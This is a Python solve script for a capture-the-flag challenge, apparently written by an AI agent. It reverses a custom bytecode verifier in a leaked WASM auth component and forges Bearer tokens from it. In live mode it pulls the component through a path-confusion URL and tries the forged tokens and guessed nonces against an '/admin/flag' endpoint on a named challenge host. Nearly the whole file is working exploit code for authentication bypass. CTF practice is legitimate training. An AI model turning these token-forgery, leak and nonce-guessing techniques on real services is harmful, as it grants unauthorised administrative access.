#!/usr/bin/env python3
"""
Confused Component - Rev helper.

Offline mode (default): read DATA/api_info_sample.json + DATA/auth_component.wasm,
reconstruct the CCVM equations, produce a candidate Bearer token, and self-check
that the generated proof satisfies the CCVM relation.

Live mode (for the operator only): pass --base-url http://chal3.teagod.tech:<port>
to fetch /api/info and the leaked auth component, then try the generated tokens
against /admin/flag.  This script does not contact anything unless --base-url is
provided.
"""
from __future__ import annotations

import argparse
import base64
import hashlib
import json
import re
import sys
import time
import urllib.error
import urllib.request
from collections import OrderedDict
from dataclasses import dataclass
from pathlib import Path
from typing import Any, Iterable

FLAG_RE = re.compile(r"NHNC\{[^}\r\n\s]{1,240}\}")
B64URL_ALPHABET = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_"


@dataclass(frozen=True)
class Record:
    index: int
    payload_a: int
    proof_a: int
    payload_b: int
    proof_b: int
    imm: int
    digest_off: int
    raw_hex: str


@dataclass(frozen=True)
class CCVM:
    offset: int
    digest_len: int
    flags: int
    code_len: int
    digest: bytes
    records: tuple[Record, ...]


def b64u(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).decode("ascii").rstrip("=")


def compact_json(obj: Any) -> bytes:
    # The final operator hint explicitly says compact separators and key order matter.
    return json.dumps(obj, separators=(",", ":"), ensure_ascii=False).encode("utf-8")


def load_json_ordered(path: Path) -> OrderedDict[str, Any]:
    return json.loads(path.read_text(encoding="utf-8"), object_pairs_hook=OrderedDict)


def rol8(x: int, n: int) -> int:
    n &= 7
    return ((x << n) | (x >> (8 - n))) & 0xFF


def parse_ccvm(wasm: bytes) -> CCVM:
    marker = b"CCVM1@"
    off = wasm.index(marker)
    blob = wasm[off:]
    digest_len = blob[5]
    flags = blob[6]
    code_len = int.from_bytes(blob[7:9], "little")
    digest = blob[9 : 9 + digest_len]
    code = blob[9 + digest_len : 9 + digest_len + code_len]
    if digest_len != 64 or flags != 0:
        raise ValueError(f"unexpected CCVM header: digest_len={digest_len} flags={flags}")

    records: list[Record] = []
    pc = 0
    while pc < len(code):
        if code[pc] == 0xFF:
            break
        raw = code[pc : pc + 28]
        if len(raw) != 28:
            raise ValueError(f"truncated CCVM record at pc={pc}")
        # Expected record layout, observed in every saved component:
        # 02 r0 payload_a; 03 r1 proof_a; 04 r0 r1;
        # 02 r2 payload_b; 03 r3 proof_b; 05 r2 r3;
        # 06 r2 imm; 0a r0 r0 r2; 08 digest_off 00
        expected_op_positions = {
            0: 0x02,
            3: 0x03,
            6: 0x04,
            9: 0x02,
            12: 0x03,
            15: 0x05,
            18: 0x06,
            21: 0x0A,
            25: 0x08,
        }
        for pos, op in expected_op_positions.items():
            if raw[pos] != op:
                raise ValueError(f"unexpected opcode at record {len(records)} +{pos}: got {raw[pos]:02x}, want {op:02x}")
        if raw[1] != 0 or raw[4] != 1 or raw[10] != 2 or raw[13] != 3:
            raise ValueError(f"unexpected load registers in record {len(records)}: {raw.hex()}")
        if raw[7:9] != b"\x00\x01" or raw[16:18] != b"\x02\x03" or raw[19] != 2 or raw[22:25] != b"\x00\x00\x02":
            raise ValueError(f"unexpected ALU registers in record {len(records)}: {raw.hex()}")
        records.append(
            Record(
                index=len(records),
                payload_a=raw[2],
                proof_a=raw[5],
                payload_b=raw[11],
                proof_b=raw[14],
                imm=raw[20],
                digest_off=int.from_bytes(raw[26:28], "little"),
                raw_hex=raw.hex(),
            )
        )
        pc += 28
    if len(records) != 8:
        raise ValueError(f"expected 8 records, got {len(records)}")
    return CCVM(off, digest_len, flags, code_len, digest, tuple(records))


def ccvm_lhs(payload: bytes, proof: bytes, r: Record) -> int:
    def pbyte(i: int) -> int:
        return payload[i] if 0 <= i < len(payload) else 0

    left = pbyte(r.payload_a) ^ proof[r.proof_a]
    right = rol8((pbyte(r.payload_b) + proof[r.proof_b]) & 0xFF, r.imm)
    return (left + right) & 0xFF


def verify_ccvm(payload: bytes, proof: bytes, ccvm: CCVM) -> bool:
    if len(proof) != 16:
        return False
    return all(ccvm_lhs(payload, proof, r) == ccvm.digest[r.digest_off] for r in ccvm.records)


def solve_ascii_proof(payload_for_vm: bytes, ccvm: CCVM, alphabet: bytes = B64URL_ALPHABET) -> bytes:
    """Invert the eight independent CCVM byte equations.

    This uses the opcode semantics recovered by the previous attempts and checked
    against the CCVM record layout:
      ((payload[a] xor proof[x]) + rol8(payload[b] + proof[y], imm)) & 0xff
        == digest[digest_off]

    The proof is constrained to base64url-safe ASCII so it can be used directly as
    the JSON proof string and as the proof bytes seen by the VM.
    """
    proof = bytearray(16)
    for r in ccvm.records:
        pa = payload_for_vm[r.payload_a] if r.payload_a < len(payload_for_vm) else 0
        pb = payload_for_vm[r.payload_b] if r.payload_b < len(payload_for_vm) else 0
        target = ccvm.digest[r.digest_off]
        best: tuple[int, int] | None = None
        for qa in alphabet:
            for qb in alphabet:
                lhs = ((pa ^ qa) + rol8((pb + qb) & 0xFF, r.imm)) & 0xFF
                if lhs == target:
                    best = (qa, qb)
                    break
            if best is not None:
                break
        if best is None:
            raise ValueError(f"no base64url-safe proof pair for record {r.index}")
        proof[r.proof_a] = best[0]
        proof[r.proof_b] = best[1]
    out = bytes(proof)
    if not verify_ccvm(payload_for_vm, out, ccvm):
        raise AssertionError("internal proof solver produced a proof that does not verify")
    return out


def nonce_candidates(info: OrderedDict[str, Any], explicit: str | None = None) -> list[tuple[str, str]]:
    if explicit is not None:
        return [("explicit", explicit)]
    team = str(info["team"])
    server_time = str(info["server_time"])

    # Primary guess: the conventional Python construction for a deterministic
    # nonce from the two hinted fields.  Other nearby deterministic constructions
    # are included for operator live-testing because the offline bundle has no
    # server oracle for the nonce alone.
    materials: list[tuple[str, bytes]] = [
        ("team_colon_time", f"{team}:{server_time}".encode()),
        ("team_time", f"{team}{server_time}".encode()),
        ("time_colon_team", f"{server_time}:{team}".encode()),
        ("team_pipe_time", f"{team}|{server_time}".encode()),
        ("team_dash_time", f"{team}-{server_time}".encode()),
        (
            "json_team_server_time",
            json.dumps(OrderedDict([("team", team), ("server_time", int(server_time))]), separators=(",", ":")).encode(),
        ),
    ]
    out: list[tuple[str, str]] = []
    seen: set[str] = set()

    def add(label: str, value: str) -> None:
        if value not in seen:
            seen.add(value)
            out.append((label, value))

    for label, raw in materials:
        sha_raw = hashlib.sha256(raw).digest()
        sha = sha_raw.hex()
        sha_b64 = b64u(sha_raw)
        add(f"sha256_{label}_hex16", sha[:16])
        add(f"sha256_{label}_hex32", sha[:32])
        add(f"sha256_{label}_hex64", sha)
        add(f"sha256_{label}_b64u16", sha_b64[:16])
        add(f"sha256_{label}_b64u22", sha_b64[:22])
        add(f"sha256_{label}_b64u43", sha_b64)
    for label, raw in materials[:3]:
        add(f"md5_{label}_hex16", hashlib.md5(raw).hexdigest()[:16])  # nosec: CTF nonce hypothesis
        add(f"md5_{label}_hex32", hashlib.md5(raw).hexdigest())  # nosec: CTF nonce hypothesis
    add("server_time_string", server_time)
    add("team_prefix16", team[:16])
    return out


def admin_payload_with_proof(info: OrderedDict[str, Any], nonce: str, proof_text: str) -> OrderedDict[str, Any]:
    # Exact key order used for the primary solution: copy /api/info order verbatim,
    # then append the two hinted fields.
    obj: OrderedDict[str, Any] = OrderedDict()
    for k, v in info.items():
        obj[k] = v
    obj["nonce"] = nonce
    obj["proof"] = proof_text
    return obj


def make_candidate(info: OrderedDict[str, Any], ccvm: CCVM, nonce_label: str, nonce: str) -> dict[str, Any]:
    # In the canonical /api/info-order payload, the proof field is appended after
    # the first 47 bytes that the CCVM reads, so solving with an empty proof field
    # and with the final proof field gives identical VM input for all used offsets.
    payload_stub = admin_payload_with_proof(info, nonce, "")
    payload_stub_bytes = compact_json(payload_stub)
    proof = solve_ascii_proof(payload_stub_bytes, ccvm)
    proof_text = proof.decode("ascii")
    admin_payload = admin_payload_with_proof(info, nonce, proof_text)
    payload_bytes = compact_json(admin_payload)
    if not verify_ccvm(payload_bytes, proof, ccvm):
        raise AssertionError("final admin payload does not verify under CCVM")
    outer = OrderedDict([("admin_payload", admin_payload), ("proof", proof_text)])
    token = b64u(compact_json(outer))
    return {
        "nonce_label": nonce_label,
        "nonce": nonce,
        "proof": proof_text,
        "proof_hex": proof.hex(),
        "payload_json": payload_bytes.decode("utf-8"),
        "payload_sha256": hashlib.sha256(payload_bytes).hexdigest(),
        "outer_json": compact_json(outer).decode("utf-8"),
        "bearer_token": token,
        "authorization": "Bearer " + token,
        "verified_offline": True,
        "equations": [
            {
                "record": r.index,
                "payload_offsets": [r.payload_a, r.payload_b],
                "proof_offsets": [r.proof_a, r.proof_b],
                "imm": r.imm,
                "digest_off": r.digest_off,
                "lhs": ccvm_lhs(payload_bytes, proof, r),
                "target": ccvm.digest[r.digest_off],
            }
            for r in ccvm.records
        ],
    }


def fetch_url(url: str, headers: dict[str, str] | None = None, timeout: float = 8.0) -> tuple[int | None, dict[str, str], bytes, str]:
    req = urllib.request.Request(url, headers=headers or {"User-Agent": "gpt-ccvm-solve/1.0"})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:  # nosec: CTF operator-supplied URL
            return r.status, dict(r.headers.items()), r.read(1_000_000), ""
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers.items()), e.read(1_000_000), ""
    except Exception as e:  # pragma: no cover - network-only path
        return None, {}, b"", f"{type(e).__name__}: {e}"


def fetch_live_inputs(base_url: str) -> tuple[OrderedDict[str, Any], bytes]:
    base = base_url.rstrip("/")
    status, _headers, body, err = fetch_url(base + "/api/info", timeout=10)
    if status != 200:
        raise RuntimeError(f"GET /api/info failed: status={status} error={err!r} body={body[:200]!r}")
    info = json.loads(body.decode("utf-8"), object_pairs_hook=OrderedDict)

    # The Web solve path is the stable way prior attempts fetched the leaked auth bytes.
    status, _headers, wasm, err = fetch_url(base + "/assets/manual.css;name=auth;handler=component", timeout=10)
    if status != 200 or not wasm.startswith(b"\x00asm"):
        raise RuntimeError(f"component fetch failed: status={status} error={err!r} body_prefix={wasm[:80]!r}")
    return info, wasm


def find_flags(status: int | None, headers: dict[str, str], body: bytes) -> list[str]:
    text = body.decode("utf-8", "replace")
    flags = set(FLAG_RE.findall(text))
    for value in headers.values():
        flags.update(FLAG_RE.findall(value))
    return sorted(flags)


def main() -> int:
    ap = argparse.ArgumentParser()
    here = Path(__file__).resolve().parent
    ap.add_argument("--api-info", type=Path, default=(here / "../../DATA/api_info_sample.json").resolve())
    ap.add_argument("--wasm", type=Path, default=(here / "../../DATA/auth_component.wasm").resolve())
    ap.add_argument("--base-url", help="optional live challenge instance URL; omitted for offline-only mode")
    ap.add_argument("--nonce", help="force a nonce value instead of generating nonce candidates")
    ap.add_argument("--max-candidates", type=int, default=48)
    ap.add_argument("--out", type=Path, default=here / "offline_candidate_tokens.json")
    args = ap.parse_args()

    if args.base_url:
        info, wasm = fetch_live_inputs(args.base_url)
    else:
        info = load_json_ordered(args.api_info)
        wasm = args.wasm.read_bytes()

    ccvm = parse_ccvm(wasm)
    candidates = []
    for nonce_label, nonce in nonce_candidates(info, args.nonce)[: args.max_candidates]:
        candidates.append(make_candidate(info, ccvm, nonce_label, nonce))

    result: dict[str, Any] = {
        "source": "live" if args.base_url else "offline",
        "base_url": args.base_url or "",
        "ccvm": {
            "offset": ccvm.offset,
            "digest_len": ccvm.digest_len,
            "flags": ccvm.flags,
            "code_len": ccvm.code_len,
            "digest_hex": ccvm.digest.hex(),
            "records": [r.__dict__ for r in ccvm.records],
        },
        "info": info,
        "candidate_count": len(candidates),
        "candidates": candidates,
        "flag": "",
        "live_results": [],
    }

    if args.base_url:
        base = args.base_url.rstrip("/")
        for idx, cand in enumerate(candidates):
            status, headers, body, err = fetch_url(
                base + "/admin/flag",
                headers={"User-Agent": "gpt-ccvm-solve/1.0", "Authorization": cand["authorization"]},
                timeout=10,
            )
            flags = [f for f in find_flags(status, headers, body) if "p4th_1s_n0t_4lw4ys" not in f]
            row = {
                "idx": idx,
                "nonce_label": cand["nonce_label"],
                "status": status,
                "error": err,
                "body_prefix": body[:300].decode("utf-8", "replace"),
                "headers": headers,
                "flags": flags,
            }
            result["live_results"].append(row)
            if flags:
                result["flag"] = flags[0]
                break
            # Avoid hammering a single-threaded instance when trying nonce hypotheses.
            time.sleep(0.05)

    args.out.write_text(json.dumps(result, indent=2, sort_keys=False) + "\n", encoding="utf-8")

    primary = candidates[0]
    summary = {
        "out": str(args.out),
        "source": result["source"],
        "team": info.get("team"),
        "server_time": info.get("server_time"),
        "primary_nonce_label": primary["nonce_label"],
        "primary_nonce": primary["nonce"],
        "primary_proof": primary["proof"],
        "primary_verified_offline": primary["verified_offline"],
        "flag": result.get("flag", ""),
    }
    print(json.dumps(summary, indent=2, sort_keys=False))
    return 0 if (not args.base_url or result.get("flag")) else 1


if __name__ == "__main__":
    raise SystemExit(main())
